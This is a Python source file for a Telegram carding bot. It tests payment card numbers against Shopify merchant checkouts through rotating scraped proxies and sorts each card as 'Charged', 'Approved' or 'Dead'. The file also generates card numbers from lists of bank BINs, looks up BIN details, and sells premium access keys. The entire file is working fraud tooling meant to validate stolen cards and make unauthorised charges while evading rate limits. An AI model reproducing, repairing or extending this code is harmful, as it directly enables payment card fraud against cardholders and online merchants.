from telethon import Button
from telethon.tl.functions.channels import GetParticipantRequest
from telethon.tl.functions.messages import CheckChatInviteRequest, ExportChatInviteRequest, GetFullChatRequest
from telethon.errors import FloodWaitError
import asyncio
import aiohttp
import aiofiles
import os
import random
import time
import re
import json
import secrets
from datetime import datetime, timedelta
from config import (
    bot, OWNER_ID, OWNER_NAME, MAIN_CHANNEL_ID, MAIN_CHANNEL_URL,
    OWNER_UNDER5_CHAT_ID, HIT_GROUP_TARGET, SHOPIFY_APIS, _disabled_apis,
    _api_metrics, PREMIUM_FILE, SITES_FILE, PROXY_FILE, USER_SITES_FILE,
    KEYS_FILE, USED_KEYS_FILE, premium_emoji, get_file_lines, is_admin,
    is_premium, _is_strict_owner, _is_any_admin, get_daily_usage,
    update_daily_usage, get_indian_time, notify_owner_alert, send_to_chat,
    sync_channel_runtime, pick_shopify_api, record_api_result, is_global_paused,
    is_maintenance
)

API_FAIL_COUNT = 0
API_FAIL_LOCK = asyncio.Lock()
active_sessions = {}
MERGE_SESSIONS = {}


async def _resolve_target_entity(target):
    if isinstance(target, str):
        s = target.strip()
        if re.fullmatch(r"-?\d+", s):
            target = int(s)
        else:
            m = re.search(r"(?:https?://t\.me/\+|t\.me/\+|^\+)([A-Za-z0-9_-]+)$", s)
            if m:
                invite_hash = m.group(1)
                try:
                    invite_info = await bot(CheckChatInviteRequest(hash=invite_hash))
                    chat_obj = getattr(invite_info, "chat", None)
                    if chat_obj is not None:
                        return chat_obj
                except Exception as e:
                    print(f"CheckChatInviteRequest error for {target}: {e}")
    return await bot.get_entity(target)


async def check_single_target_joined(user_id, target):
    try:
        entity = await _resolve_target_entity(target)
        try:
            participant = await bot(GetParticipantRequest(channel=entity, participant=user_id))
            if getattr(participant, "participant", None) is not None:
                return True
        except Exception:
            pass
        try:
            perms = await bot.get_permissions(entity, user_id)
            if getattr(perms, "is_banned", False) or getattr(perms, "is_kicked", False):
                return False
            if bool(
                getattr(perms, "is_member", False)
                or getattr(perms, "is_admin", False)
                or getattr(perms, "is_creator", False)
            ):
                return True
        except Exception:
            pass
        try:
            if getattr(entity, "id", None) and not getattr(entity, "megagroup", False) and not getattr(entity, "broadcast", False):
                full = await bot(GetFullChatRequest(chat_id=entity.id))
                participants = getattr(getattr(full, "full_chat", None), "participants", None)
                for p in getattr(participants, "participants", []) or []:
                    if getattr(p, "user_id", None) == user_id:
                        return True
        except Exception:
            pass
        return False
    except Exception as e:
        print(f"check_single_target_joined error ({target} -> {user_id}): {e}")
        return False


async def check_force_join(user_id):
    if is_admin(user_id):
        return True, []
    targets = sync_channel_runtime()
    missing = []
    for item in targets:
        joined = await check_single_target_joined(user_id, item["id"])
        if not joined:
            missing.append(item)
    return len(missing) == 0, missing


def build_force_join_buttons(missing_targets=None):
    targets = missing_targets if missing_targets else sync_channel_runtime()
    rows = []
    for i in range(0, len(targets), 2):
        pair = targets[i:i + 2]
        rows.append([Button.url(t["label"], t.get("url") or MAIN_CHANNEL_URL) for t in pair])
    rows.append([Button.inline("𝙑𝙀𝙍𝙄𝙁𝙔 𝙅𝙊𝙄𝙉 ✅", b"verify_force_join")])
    return rows


async def gate_user_access(event, require_full_check=True):
    user_id = event.sender_id
    if is_admin(user_id):
        return True

    if is_maintenance():
        await event.reply(
            premium_emoji(
                "<b>╭──────────────────────────╮</b>\n"
                "<b>│  🚧 𝙈𝘼𝙄𝙉𝙏𝙀𝙉𝘼𝙉𝘾𝙀 🚧  │</b>\n"
                "<b>╰──────────────────────────╯</b>\n"
                "<blockquote><b>⚠️ Bot abhi maintenance mein hai. Sirf Admin access kar sakta hai.</b></blockquote>\n"
                f"<b>👑 Owner: <a href=\"tg://user?id={OWNER_ID}\">{OWNER_NAME}</a></b>"
            ),
            parse_mode="html"
        )
        return False

    if require_full_check:
        ok, missing = await check_force_join(user_id)
        if not ok:
            lines = "\n".join([f"• <b>{t['label']}</b>" for t in missing])
            msg = (
                "<b>╭──────────────────────────╮</b>\n"
                "<b>│  🚫 𝙁𝙊𝙍𝘾𝙀 𝙅𝙊𝙄𝙉 𝙂𝘼𝙏𝙀 🚫  │</b>\n"
                "<b>╰──────────────────────────╯</b>\n"
                "<b>⚠️ Bot access unlock karne ke liye neeche diye gaye sabhi channels & groups join karo:</b>\n\n"
                f"<blockquote>{lines}</blockquote>\n"
                "<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>\n"
                "<b>✅ Join karne ke baad <u>VERIFY JOIN</u> dabao.</b>"
            )
            await event.reply(premium_emoji(msg), buttons=build_force_join_buttons(missing), parse_mode="html")
            return False

    return True


async def check_shopify_api_health(api_url: str) -> tuple[bool, int, str]:
    test_site = "https://riverbendhomedev.myshopify.com"
    test_card = "4031630422575208|01|2030|280"
    proxies = load_proxies()
    proxy_param = f"&proxy={random.choice(proxies)}" if proxies else ""
    url = f"{api_url.rstrip('?')}?site={test_site}&cc={test_card}{proxy_param}"
    t0 = time.monotonic()
    try:
        timeout = aiohttp.ClientTimeout(total=15, connect=6)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url) as resp:
                ms = int((time.monotonic() - t0) * 1000)
                if resp.status != 200:
                    record_api_result(api_url, False, ms)
                    return False, ms, f"HTTP {resp.status}"
                raw = await resp.json(content_type=None)
                if not isinstance(raw, dict):
                    record_api_result(api_url, False, ms)
                    return False, ms, "Invalid JSON"
                record_api_result(api_url, True, ms)
                return True, ms, str(raw.get("Response", "OK"))[:40]
    except Exception as e:
        ms = int((time.monotonic() - t0) * 1000)
        record_api_result(api_url, False, ms)
        return False, ms, f"{type(e).__name__}"


# ============================================================
# SITE & PROXY MANAGEMENT
# ============================================================
def load_sites():
    return get_file_lines(SITES_FILE)


PROXYSCRAPE_URL = os.getenv(
    "PROXYSCRAPE_URL",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all"
).strip()


def parse_proxy_entry(proxy_str: str) -> dict | None:
    p = (proxy_str or "").strip()
    if not p:
        return None
    p = re.sub(r"^\d+\.\s*", "", p).strip()
    if not p:
        return None

    scheme = "http"
    m_scheme = re.match(r"^(https?|socks4|socks5)://(.+)$", p, re.IGNORECASE)
    rest = p
    if m_scheme:
        scheme = m_scheme.group(1).lower()
        rest = m_scheme.group(2).strip()

    user = ""
    pwd = ""
    host = ""
    port = ""

    if "@" in rest:
        auth_part, hp_part = rest.rsplit("@", 1)
        if ":" in auth_part:
            user, pwd = auth_part.split(":", 1)
        else:
            user, pwd = auth_part, ""
        hp_parts = hp_part.strip().split(":")
        if len(hp_parts) >= 2:
            host, port = hp_parts[0].strip(), hp_parts[1].strip()
    else:
        col_parts = rest.split(":")
        if len(col_parts) == 2:
            host, port = col_parts[0].strip(), col_parts[1].strip()
        elif len(col_parts) == 4:
            host, port, user, pwd = [x.strip() for x in col_parts]
        elif len(col_parts) > 4:
            host, port, user = col_parts[0].strip(), col_parts[1].strip(), col_parts[2].strip()
            pwd = ":".join(col_parts[3:]).strip()

    if not host or not port.isdigit():
        return None
    port_num = int(port)
    if port_num < 1 or port_num > 65535:
        return None

    if user or pwd:
        url = f"{scheme}://{user}:{pwd}@{host}:{port_num}"
    else:
        url = f"{scheme}://{host}:{port_num}"

    return {
        "raw": p,
        "scheme": scheme,
        "host": host,
        "port": port_num,
        "user": user,
        "pwd": pwd,
        "url": url,
    }


def _normalize_proxy_url(proxy_str: str) -> str | None:
    parsed = parse_proxy_entry(proxy_str)
    return parsed["url"] if parsed else None


def extract_proxies_from_text(content: str) -> list[str]:
    if not content:
        return []
    found = []
    seen = set()
    s_strip = content.strip()
    if s_strip.startswith(("[", "{")):
        try:
            obj = json.loads(s_strip)
            items = obj if isinstance(obj, list) else (obj.get("proxies") if isinstance(obj, dict) else [])
            if isinstance(items, list):
                for it in items:
                    cand = str(it.get("proxy") if isinstance(it, dict) else it).strip()
                    if parse_proxy_entry(cand) and cand not in seen:
                        seen.add(cand)
                        found.append(cand)
                if found:
                    return found
        except Exception:
            pass

    for line in content.splitlines():
        for token in re.split(r"[\s,;]+", line.strip()):
            tok = token.strip()
            if not tok:
                continue
            if parse_proxy_entry(tok) and tok not in seen:
                seen.add(tok)
                found.append(tok)
    return found


async def fetch_and_save_proxyscrape_proxies(url: str = PROXYSCRAPE_URL, max_count: int = 200) -> tuple[bool, int, str]:
    target_url = (url or PROXYSCRAPE_URL).strip()
    try:
        timeout = aiohttp.ClientTimeout(total=20, connect=10)
        headers = {"User-Agent": "Mozilla/5.0"}
        async with aiohttp.ClientSession(timeout=timeout, headers=headers) as sess:
            async with sess.get(target_url) as resp:
                if resp.status != 200:
                    err = f"ProxyScrape HTTP {resp.status}"
                    await notify_owner_alert("PROXYSCRAPE ERROR", err)
                    return False, 0, err
                body = await resp.text(errors="ignore")
    except Exception as e:
        err = f"ProxyScrape fetch failed: {str(e)[:120]}"
        await notify_owner_alert("PROXYSCRAPE ERROR", err)
        return False, 0, err

    parsed_list = extract_proxies_from_text(body)
    if not parsed_list:
        for line in body.splitlines():
            p = line.strip()
            if p and ":" in p:
                parsed_list.append(p)

    unique_proxies = list(dict.fromkeys(p.strip() for p in parsed_list if p.strip()))
    if max_count and len(unique_proxies) > max_count:
        unique_proxies = unique_proxies[:max_count]

    if not unique_proxies:
        err = "ProxyScrape se 0 valid proxies aayi."
        await notify_owner_alert("NO PROXIES", err)
        return False, 0, err

    async with aiofiles.open(PROXY_FILE, "w", encoding="utf-8") as f:
        for p in unique_proxies:
            await f.write(f"{p}\n")

    return True, len(unique_proxies), f"Loaded {len(unique_proxies)} proxies from ProxyScrape"


def load_proxies():
    if not os.path.exists(PROXY_FILE):
        return []
    try:
        with open(PROXY_FILE, "r", encoding="utf-8", errors="ignore") as f:
            return [line.strip() for line in f if line.strip() and not line.strip().startswith("#")]
    except Exception as e:
        print(f"Error reading {PROXY_FILE}: {e}")
        return get_file_lines(PROXY_FILE)


async def load_user_sites():
    if not os.path.exists(USER_SITES_FILE):
        return {}
    try:
        async with aiofiles.open(USER_SITES_FILE, "r", encoding="utf-8") as f:
            content = await f.read()
        return json.loads(content)
    except Exception:
        return {}


async def save_user_sites(data):
    async with aiofiles.open(USER_SITES_FILE, "w", encoding="utf-8") as f:
        await f.write(json.dumps(data, indent=4))


def get_user_sites_sync(user_id):
    if not os.path.exists(USER_SITES_FILE):
        return []
    try:
        with open(USER_SITES_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        return data.get(str(user_id), [])
    except Exception:
        return []


async def add_user_site(user_id, site):
    data = await load_user_sites()
    user_sites = data.get(str(user_id), [])
    if site not in user_sites:
        user_sites.append(site)
        data[str(user_id)] = user_sites
        await save_user_sites(data)
        return True
    return False


async def remove_user_site(user_id, site):
    data = await load_user_sites()
    user_sites = data.get(str(user_id), [])
    if site in user_sites:
        user_sites.remove(site)
        if user_sites:
            data[str(user_id)] = user_sites
        else:
            data.pop(str(user_id), None)
        await save_user_sites(data)
        return True
    return False


async def clear_user_sites(user_id):
    data = await load_user_sites()
    if str(user_id) in data:
        del data[str(user_id)]
        await save_user_sites(data)
        return True
    return False


def get_checker_sites(user_id):
    user_sites = get_user_sites_sync(user_id)
    if user_sites:
        return user_sites
    return load_sites()


# ============================================================
# CARD EXTRACTION, GENERATION & BIN LOOKUP
# ============================================================
def extract_cc(text):
    pattern = r"(\d{15,16})\|(\d{2})\|(\d{2,4})\|(\d{3,4})"
    matches = re.findall(pattern, text)
    cards = []
    for card, month, year, cvv in matches:
        if len(year) == 2:
            year = "20" + year
        cards.append(f"{card}|{month}|{year}|{cvv}")
    return cards


def generate_cc(bin_prefix, count=10):
    cards = []
    for _ in range(count):
        remaining = 16 - len(bin_prefix)
        card_num = bin_prefix + "".join(str(random.randint(0, 9)) for _ in range(remaining))
        month = random.randint(1, 12)
        year = random.randint(2026, 2030)
        cvv = random.randint(100, 999)
        cards.append(f"{card_num[:16]}|{month:02d}|{year}|{cvv}")
    return cards


def generate_fake_cc():
    bins = [
        "414720", "400022", "424631", "443044", "438787", "456598",
        "423698", "414740", "481169", "539295", "402018", "434258",
        "478200", "520711", "426684", "400167", "446540", "459360",
        "531278", "515678", "424721", "438854", "481582", "552492",
        "464018", "427088", "514616", "438857", "481583", "474488"
    ]
    bin_prefix = random.choice(bins)
    remaining = 16 - len(bin_prefix)
    card_num = bin_prefix + "".join(str(random.randint(0, 9)) for _ in range(remaining))
    month = random.randint(1, 12)
    year = random.randint(2027, 2030)
    cvv = random.randint(100, 999)
    return f"{card_num[:16]}|{month:02d}|{year}|{cvv}"


async def get_bin_info(card_number):
    try:
        bin_number = card_number[:6]
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f"https://bins.antipublic.cc/bins/{bin_number}") as res:
                if res.status != 200:
                    return "BIN Info Not Found", "-", "-", "-", "-", ""
                data = await res.json(content_type=None)
                return (
                    data.get("brand", "-"),
                    data.get("type", "-"),
                    data.get("level", "-"),
                    data.get("bank", "-"),
                    data.get("country_name", "-"),
                    data.get("country_flag", "")
                )
    except Exception:
        return "-", "-", "-", "-", "-", ""


# ============================================================
# KEY GENERATION & REDEMPTION
# ============================================================
def generate_key(days: int) -> str:
    return f"{secrets.token_hex(16).upper()}-{int(days)}D"


def redeem_key(key: str, user_id: int) -> str:
    key = (key or "").strip().upper()
    if not key:
        return "invalid"

    issued = {k.upper() for k in get_file_lines(KEYS_FILE)}
    if key not in issued:
        return "invalid"

    used = set()
    if os.path.exists(USED_KEYS_FILE):
        for line in get_file_lines(USED_KEYS_FILE):
            used.add(line.split("|", 1)[0].strip().upper())
    if key in used:
        return "used"

    m = re.match(r"^([0-9A-F]+)-(\d+)D$", key)
    if not m:
        return "invalid"
    try:
        days = int(m.group(2))
        if days < 1 or days > 3650:
            return "invalid"
    except Exception:
        return "invalid"

    if is_premium(user_id):
        return "already_premium"

    expiry = (datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d %H:%M:%S")
    with open(PREMIUM_FILE, "a", encoding="utf-8") as f:
        f.write(f"{user_id}|{expiry}\n")

    with open(USED_KEYS_FILE, "a", encoding="utf-8") as f:
        f.write(f"{key}|{user_id}|{datetime.now().isoformat()}\n")

    return "success"


# ============================================================
# SITE / PROXY HEALTH & SHOPIFY CHECKER ENGINE
# ============================================================
_DEAD_INDICATORS = (
    "receipt id is empty", "handle is empty", "product id is empty",
    "tax amount is empty", "payment method identifier is empty",
    "invalid url", "error in 1st req", "error in 1 req",
    "cloudflare", "connection failed", "timed out",
    "access denied", "tlsv1 alert", "ssl routines",
    "could not resolve", "domain name not found",
    "name or service not known", "openssl ssl_connect",
    "empty reply from server", "httperror504", "http error",
    "timeout", "unreachable", "ssl error",
    "502", "503", "504", "bad gateway", "service unavailable",
    "gateway timeout", "network error", "connection reset",
    "failed to detect product", "failed to create checkout",
    "failed to tokenize card", "failed to get proposal data",
    "submit rejected", "handle error", "http 404",
    "delivery_delivery_line_detail_changed", "delivery_address2_required",
    "url rejected", "malformed input", "amount_too_small", "amount too small",
    "site dead", "captcha_required", "captcha required", "site errors", "failed",
    "all products sold out", "no_session_token", "tokenize_fail",
    "merchandise_expected_price_mismatch", "payments_credit_card_generic",
    "payments_payment_flexibility_terms_id_mismatch",
    "failed to get session token", "no valid payment method found",
    "unable to get payment token", "cart failed with status 503",
    "invalid json response", "expecting value", "site not supported",
    "no valid products", "no_products", "no products", "product not found",
    "sold_out", "sold out", "product price too high", "site requires login",
    "proxy error", "status: 4", "error processing card",
    "generic_error", "429", "rate limit", "too many requests"
)


def is_dead_site_error(msg):
    if not msg:
        return True
    msg_lower = str(msg).lower()
    return any(x in msg_lower for x in _DEAD_INDICATORS)


def _extract_price_from_payload(payload: dict) -> str:
    if not isinstance(payload, dict):
        return "-"
    candidate_keys = (
        "Price", "price", "Amount", "amount", "Total", "total",
        "PriceAmount", "price_amount", "CheckoutPrice", "checkout_price",
        "TotalAmount", "total_amount", "Subtotal", "subtotal", "Value", "value"
    )
    containers = [payload]
    for ck in ("data", "result", "checkout", "payment", "quote", "order", "cart"):
        sub = payload.get(ck)
        if isinstance(sub, dict):
            containers.append(sub)

    for cont in containers:
        for k in candidate_keys:
            val = cont.get(k)
            if val is None:
                continue
            if isinstance(val, (int, float)):
                if float(val) > 0:
                    return f"{float(val):.2f}" if "." in str(val) or float(val) % 1 != 0 else str(int(val))
            elif isinstance(val, dict):
                for sub_k in ("amount", "value", "price", "total", "formatted"):
                    sv = val.get(sub_k)
                    if sv is not None and str(sv).strip() not in ("", "-", "?", "none", "null", "n/a", "na"):
                        return str(sv).strip()
            else:
                s = str(val).strip()
                if s and s.lower() not in ("-", "?", "none", "null", "n/a", "na", "undefined"):
                    m = re.search(r"(\d+(?:\.\d+)?)", s.replace(",", ""))
                    if m:
                        num_str = m.group(1)
                        curr_m = re.search(r"\b([A-Za-z]{3})\b", s)
                        if curr_m:
                            return f"{num_str} {curr_m.group(1).upper()}"
                        return num_str
                    return s
    return "-"


def _format_gate_price_line(price_val, gate_label: str = "SHOPIFY PAYMENTS") -> str:
    raw_p = str(price_val or "").strip()
    if not raw_p or raw_p.lower() in ("-", "?", "none", "null", "n/a", "na", "undefined"):
        return f"{gate_label} $0.00 USD"
    m = re.search(r"(\d+(?:\.\d+)?)", raw_p.replace(",", ""))
    if not m:
        return f"{gate_label} $0.00 USD"
    amt_str = m.group(1)
    curr_m = re.search(r"\b([A-Za-z]{3})\b", raw_p)
    curr = curr_m.group(1).upper() if curr_m else "USD"
    return f"{gate_label} ${amt_str} {curr}"


async def _check_socks_tcp_handshake(host: str, port: int, version: int = 5, user: str = "", pwd: str = "", timeout_sec: float = 8.0) -> bool:
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection(host, port), timeout=timeout_sec)
        try:
            if version == 4:
                ip_bytes = bytes(map(int, "1.1.1.1".split(".")))
                req = b"\x04\x01" + port.to_bytes(2, "big") + ip_bytes + (user.encode() if user else b"") + b"\x00"
                writer.write(req)
                await asyncio.wait_for(writer.drain(), timeout=timeout_sec)
                resp = await asyncio.wait_for(reader.readexactly(8), timeout=timeout_sec)
                return len(resp) >= 2 and resp[1] == 0x5A
            else:
                if user:
                    writer.write(b"\x05\x02\x00\x02")
                else:
                    writer.write(b"\x05\x01\x00")
                await asyncio.wait_for(writer.drain(), timeout=timeout_sec)
                greet = await asyncio.wait_for(reader.readexactly(2), timeout=timeout_sec)
                if len(greet) < 2 or greet[0] != 0x05:
                    return False
                if greet[1] == 0x02:
                    if not user:
                        return False
                    auth_pkt = b"\x01" + bytes([len(user)]) + user.encode() + bytes([len(pwd)]) + pwd.encode()
                    writer.write(auth_pkt)
                    await asyncio.wait_for(writer.drain(), timeout=timeout_sec)
                    auth_resp = await asyncio.wait_for(reader.readexactly(2), timeout=timeout_sec)
                    if len(auth_resp) < 2 or auth_resp[1] != 0x00:
                        return False
                elif greet[1] != 0x00:
                    return False
                conn_pkt = b"\x05\x01\x00\x01" + bytes(map(int, "1.1.1.1".split("."))) + (80).to_bytes(2, "big")
                writer.write(conn_pkt)
                await asyncio.wait_for(writer.drain(), timeout=timeout_sec)
                conn_resp = await asyncio.wait_for(reader.readexactly(4), timeout=timeout_sec)
                return len(conn_resp) >= 2 and conn_resp[0] == 0x05 and conn_resp[1] == 0x00
        finally:
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass
    except Exception:
        return False


async def test_proxy(proxy, session=None):
    raw_proxy = (proxy or "").strip()
    proxy_url = _normalize_proxy_url(raw_proxy)
    if not proxy_url:
        return {"proxy": raw_proxy, "status": "dead", "ms": 0}

    t0 = time.monotonic()
    probe_urls = [
        "http://httpbin.org/ip",
        "http://ip-api.com/json/?fields=status,countryCode",
        "https://api.ipify.org?format=json",
    ]

    if proxy_url.lower().startswith(("http://", "https://")):
        timeout = aiohttp.ClientTimeout(total=10, connect=6)
        for p_url in probe_urls:
            try:
                async with aiohttp.ClientSession(timeout=timeout) as p_sess:
                    async with p_sess.get(p_url, proxy=proxy_url, ssl=False) as resp:
                        if resp.status in (200, 204, 403):
                            ms = int((time.monotonic() - t0) * 1000)
                            return {"proxy": raw_proxy, "status": "alive", "ms": ms}
            except Exception:
                continue

    if proxy_url.lower().startswith(("socks4://", "socks5://")):
        try:
            from aiohttp_socks import ProxyConnector
            connector = ProxyConnector.from_url(proxy_url, rdns=True)
            timeout = aiohttp.ClientTimeout(total=10, connect=6)
            async with aiohttp.ClientSession(connector=connector, timeout=timeout) as s_sess:
                async with s_sess.get("http://httpbin.org/ip") as resp:
                    if resp.status in (200, 204, 403):
                        ms = int((time.monotonic() - t0) * 1000)
                        return {"proxy": raw_proxy, "status": "alive", "ms": ms}
        except ImportError:
            try:
                parsed_s = parse_proxy_entry(raw_proxy)
                if parsed_s and parsed_s["scheme"] in ("socks4", "socks5"):
                    scheme, u, p, h, pt = parsed_s["scheme"], parsed_s["user"], parsed_s["pwd"], parsed_s["host"], parsed_s["port"]
                    ok = await _check_socks_tcp_handshake(h, pt, version=(4 if scheme == "socks4" else 5), user=u, pwd=p, timeout_sec=7.0)
                    if ok:
                        ms = int((time.monotonic() - t0) * 1000)
                        return {"proxy": raw_proxy, "status": "alive", "ms": ms}
            except Exception:
                pass
        except Exception:
            pass

    return {"proxy": raw_proxy, "status": "dead", "ms": 0}


async def check_one_site(session, site, proxies=None):
    try:
        if not site.startswith("http"):
            site = "https://" + site
        async with session.get(site, allow_redirects=True, timeout=aiohttp.ClientTimeout(total=10)) as resp:
            if resp.status >= 500 or resp.status == 404:
                return site, False
        if proxies:
            proxy = random.choice(proxies)
            test_card = "5154623245618097|03|2032|156"
            api_url = (pick_shopify_api() or SHOPIFY_APIS[0]).rstrip("?")
            url = f"{api_url}?site={site}&cc={test_card}&proxy={proxy}"
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=20)) as api_resp:
                raw = await api_resp.json(content_type=None)
            response_msg = str(raw.get("Response", "")).lower()
            if is_dead_site_error(response_msg):
                return site, False
        return site, True
    except Exception:
        return site, False


async def fast_site_check(sites, proxies=None):
    timeout = aiohttp.ClientTimeout(total=22)
    connector = aiohttp.TCPConnector(limit=25, ssl=False)
    async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
        results = await asyncio.gather(*[check_one_site(session, site, proxies=proxies) for site in sites])
    alive = [site for site, ok in results if ok]
    dead = len(results) - len(alive)
    return alive, dead


async def check_card(card, site, proxy, session=None):
    global API_FAIL_COUNT
    try:
        parts = card.split("|")
        if len(parts) != 4:
            return {
                "status": "Site Error",
                "message": "Invalid card format",
                "card": card,
                "site": site,
                "gateway": "Auto Shopify",
                "price": "-",
                "retry": False
            }

        if not site.startswith("http"):
            site = f"https://{site}"

        tried_apis = set()
        last_exc = None
        raw = None

        for _ in range(max(1, len(SHOPIFY_APIS) + 1)):
            api_url = pick_shopify_api(exclude=tried_apis)
            if not api_url:
                break
            api_url = api_url.rstrip("?")
            tried_apis.add(api_url)

            proxy_part = f"&proxy={proxy}" if proxy else ""
            url = f"{api_url}?site={site}&cc={card}{proxy_part}"
            timeout = aiohttp.ClientTimeout(total=30)
            t0 = time.monotonic()

            try:
                if session is not None:
                    async with session.get(url, timeout=timeout) as resp:
                        if resp.status >= 500 or resp.status in (402, 403, 429):
                            record_api_result(api_url, False, (time.monotonic() - t0) * 1000)
                            last_exc = RuntimeError(f"API HTTP {resp.status}")
                            continue
                        text_body = await resp.text()
                else:
                    async with aiohttp.ClientSession(timeout=timeout) as temp_session:
                        async with temp_session.get(url) as resp:
                            if resp.status >= 500 or resp.status in (402, 403, 429):
                                record_api_result(api_url, False, (time.monotonic() - t0) * 1000)
                                last_exc = RuntimeError(f"API HTTP {resp.status}")
                                continue
                            text_body = await resp.text()

                ms = (time.monotonic() - t0) * 1000
                try:
                    raw = json.loads(text_body)
                except Exception:
                    raw = None

                if not isinstance(raw, dict):
                    record_api_result(api_url, False, ms)
                    last_exc = RuntimeError(f"Non-JSON response: {text_body[:60]}")
                    continue

                record_api_result(api_url, True, ms)
                break
            except Exception as exc:
                record_api_result(api_url, False, (time.monotonic() - t0) * 1000)
                last_exc = exc
                continue

        if not isinstance(raw, dict):
            async with API_FAIL_LOCK:
                API_FAIL_COUNT += 1
            err_detail = str(last_exc)[:80] if last_exc else "All API nodes failed"
            return {
                "status": "Site Error",
                "message": f"API Error ({err_detail})",
                "card": card,
                "retry": True,
                "gateway": "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮",
                "price": "-",
                "site": site
            }

        raw_err = raw.get("error", "")
        if isinstance(raw_err, dict):
            raw_err = raw_err.get("message") or raw_err.get("code") or "Error"
        response_msg = str(raw.get("Response") or raw.get("message") or raw_err or "").strip()
        if response_msg.lower() in ("error", "error:"):
            response_msg = "Gateway Error"
        price = _extract_price_from_payload(raw)
        raw_gate = raw.get("Gateway", raw.get("Gate", raw.get("gateway", "")))
        gate = str(raw_gate).strip() if str(raw_gate or "").strip() and str(raw_gate).strip().lower() != "unknown" else "SHOPIFY PAYMENTS"
        status_raw = raw.get("Status", raw.get("status", ""))
        status_str = str(status_raw).strip()
        response_lower = response_msg.lower()

        hard_site_err = (
            "invalid url", "error in 1st req", "error in 1 req",
            "cloudflare", "connection failed", "timed out",
            "access denied", "tlsv1 alert", "ssl routines",
            "could not resolve", "domain name not found",
            "name or service not known", "openssl ssl_connect",
            "empty reply from server", "httperror504",
            "timeout", "unreachable", "ssl error",
            "bad gateway", "service unavailable", "gateway timeout",
            "network error", "connection reset",
            "failed to detect product", "failed to create checkout",
            "failed to tokenize card", "failed to get proposal data",
            "submit rejected", "handle error", "http 404",
            "url rejected", "malformed input", "site dead",
            "captcha_required", "captcha required", "site errors",
            "all products sold out", "no_session_token", "tokenize_fail",
            "failed to get session token", "no valid payment method found",
            "unable to get payment token", "invalid json response",
            "site not supported", "no valid products", "site requires login",
            "proxy error", "402", "payment required", "error processing card",
            "rate limit", "too many requests"
        )
        if any(x in response_lower for x in hard_site_err):
            async with API_FAIL_LOCK:
                API_FAIL_COUNT += 1
            return {
                "status": "Site Error",
                "message": response_msg[:150] if response_msg else "Site Error",
                "card": card,
                "retry": True,
                "gateway": gate,
                "price": price,
                "site": site
            }

        async with API_FAIL_LOCK:
            if API_FAIL_COUNT > 0:
                API_FAIL_COUNT = 0

        charged_triggers = (
            "charged", "order completed", "order_placed", "order_paid",
            "insufficient_funds", "insufficient funds", "thank you", "payment successful", "💎"
        )
        if status_str.lower() == "charged" or any(x in response_lower for x in charged_triggers):
            return {
                "status": "Charged",
                "raw_status": status_str,
                "message": response_msg[:150] if response_msg else "Charged",
                "card": card,
                "site": site,
                "gateway": gate,
                "price": price,
                "retry": False
            }

        approved_triggers = (
            "otp_required", "otp required", "approved", "live",
            "invalid_cvv", "incorrect_cvv", "invalid_cvc", "incorrect_cvc",
            "invalid cvv", "incorrect cvv", "invalid cvc", "incorrect cvc",
            "incorrect_zip", "incorrect zip", "cvv mismatch", "avs mismatch"
        )
        if status_str.lower() in ("approved", "live") or any(x in response_lower for x in approved_triggers):
            return {
                "status": "Approved",
                "raw_status": status_str,
                "message": response_msg[:150] if response_msg else "Approved",
                "card": card,
                "site": site,
                "gateway": gate,
                "price": price,
                "retry": False
            }

        return {
            "status": "Dead",
            "message": (response_msg[:150] if response_msg else "CARD_DECLINED"),
            "card": card,
            "site": site,
            "gateway": gate,
            "price": price,
            "retry": False
        }

    except asyncio.TimeoutError:
        async with API_FAIL_LOCK:
            API_FAIL_COUNT += 1
        return {
            "status": "Site Error",
            "message": "Request timeout",
            "card": card,
            "retry": True,
            "gateway": "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮",
            "price": "-",
            "site": site
        }
    except Exception as e:
        async with API_FAIL_LOCK:
            API_FAIL_COUNT += 1
        return {
            "status": "Site Error",
            "message": f"Error: {str(e)[:80]}",
            "card": card,
            "retry": True,
            "gateway": "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮",
            "price": "-",
            "site": site
        }


async def check_card_with_retry(card, sites, proxies, max_retries=12, session=None):
    if not sites:
        return {"status": "Dead", "message": "No sites available", "card": card, "gateway": "-", "price": "-", "site": None, "retry": False}

    site_pool = list(dict.fromkeys(s.strip() for s in sites if s and s.strip()))
    if not site_pool:
        site_pool = list(sites)
    random.shuffle(site_pool)

    proxy_pool = list(dict.fromkeys(p.strip() for p in proxies if p and p.strip())) if proxies else [None]
    if not proxy_pool:
        proxy_pool = [None]
    random.shuffle(proxy_pool)

    last_error = "Declined"
    last_site = None
    last_price = "-"
    last_gate = "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮"

    for attempt in range(max_retries):
        site = site_pool[attempt % len(site_pool)]
        proxy = proxy_pool[attempt % len(proxy_pool)]
        result = await check_card(card, site, proxy, session=session)
        result["site"] = site
        last_site = site
        last_price = result.get("price", "-")
        last_gate = result.get("gateway", "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮")

        if not result.get("retry"):
            return result

        last_error = result.get("message", "Declined")
        if attempt < max_retries - 1:
            await asyncio.sleep(0.2)

    clean_reason = str(last_error).replace("Site/API Error", "Declined").strip()
    if not clean_reason or clean_reason.lower() in ("error", "error:"):
        clean_reason = "Declined"
    return {
        "status": "Dead",
        "message": clean_reason[:120],
        "card": card,
        "gateway": last_gate,
        "price": last_price,
        "site": last_site,
        "retry": False
    }


# ============================================================
# HIT NOTIFICATIONS & PROGRESS / RESULT EXPORTS
# ============================================================
